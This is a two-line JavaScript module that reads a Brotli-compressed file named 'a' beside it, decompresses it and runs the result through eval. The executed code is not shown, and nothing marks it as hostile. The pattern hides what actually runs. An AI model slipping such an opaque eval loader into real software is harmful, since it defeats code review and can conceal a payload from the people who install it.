import f from'fs';import z from'zlib';
eval(''+z.brotliDecompressSync(f.readFileSync(new URL('a',import.meta.url))))
